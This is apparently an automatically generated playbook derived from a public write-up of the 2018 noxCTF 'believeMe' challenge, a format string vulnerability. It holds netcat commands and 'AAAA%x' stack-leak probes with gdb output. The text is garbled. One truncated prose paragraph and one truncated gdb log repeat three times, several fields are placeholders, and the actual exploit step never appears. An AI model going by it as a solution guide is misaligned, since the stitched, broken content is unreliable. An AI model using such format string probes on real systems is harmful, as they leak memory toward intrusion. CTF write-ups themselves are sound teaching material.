# Imported HTML

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-86C4292AC4DE4613`
> Repository: Dvd848/CTFs
> Original path: 2018_noxCTF/believeMe.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_noxCTF/believeMe.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** 2018 NoxCTF
**Difficulty:** 

## Description

What is going on here ? I don't believe you... you are crazy !!! (No ASLR) nc {target_ip} 13337 [A binary file was attached as well]*

## Concept

What is going on here ? I don't believe you... you are crazy !!! (No ASLR) nc {target_ip} 13337 [A binary file was attached as well]*

## Objective

Reproduce the documented solution for Imported HTML and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution:
- Solution: (command 2)
- Solution: (command 3)

## Tools

netcat, python, pwntools, gdb, file, git

## Phases

### exploitation: Solution:

We connect to the supplied address and receive the following output: We can then enter text, which is echoed right back at us. The connection is then immediately closed. After trying various inputs, we see the following: This application is vulnerable to a Format String attack (a good reference for Format String attacks can be found here). Let's take a look at the assembly: The program uses fgets to read the input from the user into the local input buffer, uses strcspan to replace the line feed

```bash
nc {target_ip} 13337
Someone told me that pwning makes noxāle...
But......... how ????
```

**Expected:** root@kali:/media/sf_CTFs/noxale/believe# echo "AAAA%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x" > input.txt
root@kali:/media/sf_CTFs/noxale/believe# gdb ./believeMe
GNU gdb (Debian 7.12-6+b1) 7.12.0.20161007-git
[...]
Reading symbols from ./believeMe...(no debugging symbols found)...done.
(gdb) b *0x080487E9
Breakpoint 1 at 0x80487e9
(gdb) r < input.txt
Starting program: /media/sf_CTFs/noxale/believe/believeMe < input.txt
Someone told me that pwning makes noxāle...
But......... how ???? 
AAAA804890c.f7fb95c0.d05eac00.9.ffffd560.f7e13b09.ffffd3e4.f7fb9000.41414141.252e7825.78252e78.
Breakpoint 1, 0x080487e9 in main ()
(gdb) info proc mappings
process 1744
Mapped address spaces:

 Start Addr End Addr Size Offset objfile
 0x8048000 0x8049000 0x1000 0x0 /media/sf_CTFs/noxale/believe/believeMe
 0x8049000 0x804a000 0x1000 0x0 /media/sf_CTFs/noxale/believe/believeMe
 0x804a000 0x804b000 0x1000 0x1000 /media/sf_CTFs/noxale/believe/believeMe
 0x804b000 0x806d000 0x22000 0x0 [heap]
 0xf7de3000 0xf7df

### exploitation: Solution: (command 2)

We connect to the supplied address and receive the following output: We can then enter text, which is echoed right back at us. The connection is then immediately closed. After trying various inputs, we see the following: This application is vulnerable to a Format String attack (a good reference for Format String attacks can be found here). Let's take a look at the assembly: The program uses fgets to read the input from the user into the local input buffer, uses strcspan to replace the line feed

```bash
nc {target_ip} 13337
echo "%x" | nc {target_ip} 13337
Someone told me that pwning makes noxāle...
But......... how ????
804890c
```

**Expected:** root@kali:/media/sf_CTFs/noxale/believe# echo "AAAA%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x" > input.txt
root@kali:/media/sf_CTFs/noxale/believe# gdb ./believeMe
GNU gdb (Debian 7.12-6+b1) 7.12.0.20161007-git
[...]
Reading symbols from ./believeMe...(no debugging symbols found)...done.
(gdb) b *0x080487E9
Breakpoint 1 at 0x80487e9
(gdb) r < input.txt
Starting program: /media/sf_CTFs/noxale/believe/believeMe < input.txt
Someone told me that pwning makes noxāle...
But......... how ???? 
AAAA804890c.f7fb95c0.d05eac00.9.ffffd560.f7e13b09.ffffd3e4.f7fb9000.41414141.252e7825.78252e78.
Breakpoint 1, 0x080487e9 in main ()
(gdb) info proc mappings
process 1744
Mapped address spaces:

 Start Addr End Addr Size Offset objfile
 0x8048000 0x8049000 0x1000 0x0 /media/sf_CTFs/noxale/believe/believeMe
 0x8049000 0x804a000 0x1000 0x0 /media/sf_CTFs/noxale/believe/believeMe
 0x804a000 0x804b000 0x1000 0x1000 /media/sf_CTFs/noxale/believe/believeMe
 0x804b000 0x806d000 0x22000 0x0 [heap]
 0xf7de3000 0xf7df

### exploitation: Solution: (command 3)

We connect to the supplied address and receive the following output: We can then enter text, which is echoed right back at us. The connection is then immediately closed. After trying various inputs, we see the following: This application is vulnerable to a Format String attack (a good reference for Format String attacks can be found here). Let's take a look at the assembly: The program uses fgets to read the input from the user into the local input buffer, uses strcspan to replace the line feed

```bash
echo "AAAA%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x" | nc {target_ip} 13337 && echo ""
Someone told me that pwning makes noxāle...
But......... how ????
AAAA804890c.f7fc95c0.8099dd00.9.ffffdec9.f7e24049.ffffddc4.f7fc9000.41414141.252e7825.78252e78.
echo "AAAA%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x" | nc {target_ip} 13337 && echo ""
Someone told me that pwning makes noxāle...
But......... how ????
AAAA804890c.f7fc95c0.26a07e00.9.ffffdec9.f7e24049.ffffddc4.f7fc9000.41414141.252e7825.78252e78.
echo "AAAA%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x" | nc {target_ip} 13337 && echo ""
Someone told me that pwning makes noxāle...
But......... how ????
AAAA804890c.f7fc95c0.eae92300.9.ffffdec9.f7e24049.ffffddc4.f7fc9000.41414141.252e7825.78252e78.
```

**Expected:** root@kali:/media/sf_CTFs/noxale/believe# echo "AAAA%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x" > input.txt
root@kali:/media/sf_CTFs/noxale/believe# gdb ./believeMe
GNU gdb (Debian 7.12-6+b1) 7.12.0.20161007-git
[...]
Reading symbols from ./believeMe...(no debugging symbols found)...done.
(gdb) b *0x080487E9
Breakpoint 1 at 0x80487e9
(gdb) r < input.txt
Starting program: /media/sf_CTFs/noxale/believe/believeMe < input.txt
Someone told me that pwning makes noxāle...
But......... how ???? 
AAAA804890c.f7fb95c0.d05eac00.9.ffffd560.f7e13b09.ffffd3e4.f7fb9000.41414141.252e7825.78252e78.
Breakpoint 1, 0x080487e9 in main ()
(gdb) info proc mappings
process 1744
Mapped address spaces:

 Start Addr End Addr Size Offset objfile
 0x8048000 0x8049000 0x1000 0x0 /media/sf_CTFs/noxale/believe/believeMe
 0x8049000 0x804a000 0x1000 0x0 /media/sf_CTFs/noxale/believe/believeMe
 0x804a000 0x804b000 0x1000 0x1000 /media/sf_CTFs/noxale/believe/believeMe
 0x804b000 0x806d000 0x22000 0x0 [heap]
 0xf7de3000 0xf7df

## Source

- Repository: `Dvd848/CTFs`
- Path: `2018_noxCTF/believeMe.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_noxCTF/believeMe.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
